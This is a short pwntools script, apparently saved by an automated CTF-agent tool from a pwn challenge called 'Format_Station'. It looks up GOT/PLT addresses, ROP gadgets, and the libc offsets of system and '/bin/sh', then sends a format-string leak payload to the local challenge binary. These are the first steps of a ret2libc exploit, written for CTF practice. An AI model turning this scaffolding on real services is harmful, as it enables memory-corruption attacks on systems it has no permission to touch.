# Auto-curated by CHYing-agent ScriptCurator
# Origin challenge: pwn_Pwn_02.Format_Station_格式化空间站
# Source: poc_20260523_140215.py
# Language: python
# Score: 5
# Reasons: 脚本扩展名可执行; 包含可复用解题关键词: extract; 使用常见 CTF 编程/攻击库或接口
# Curated at: 2026-05-29T15:49:19+08:00
# Digest: e6e774e91649

from pwn import *
context.log_level='error'
elf=ELF('extracted_zip/format_station')
libc=ELF('extracted_zip/libc.so.6')
print('puts_got',hex(elf.got['puts']),'puts_plt',hex(elf.plt['puts']),'main',hex(elf.symbols['main']),'vuln',hex(elf.symbols['vuln']))
rop=ROP(elf)
for g in ['pop rdi','ret','pop rsi','pop rdx']:
    try:
        if g=='ret': print('ret',hex(rop.find_gadget(['ret']).address))
        else: print(g,hex(rop.find_gadget(g.split('; ') if ';' in g else g.split()).address))
    except Exception as e: print(g,'not found',e)
print('libc puts',hex(libc.symbols['puts']),'system',hex(libc.symbols['system']),'binsh',hex(next(libc.search(b'/bin/sh'))))
# local interaction quick
io=process('extracted_zip/format_station')
print(io.recvuntil(b'Send your format beacon:',timeout=2))
io.send(b'%1$p.%2$p.%3$p.%4$p.%5$p.%6$p.%7$p.%8$p\n')
print(io.recvuntil(b'Send your access packet:',timeout=2))
io.send(b'AAAA\n')
print(io.recvall(timeout=1))
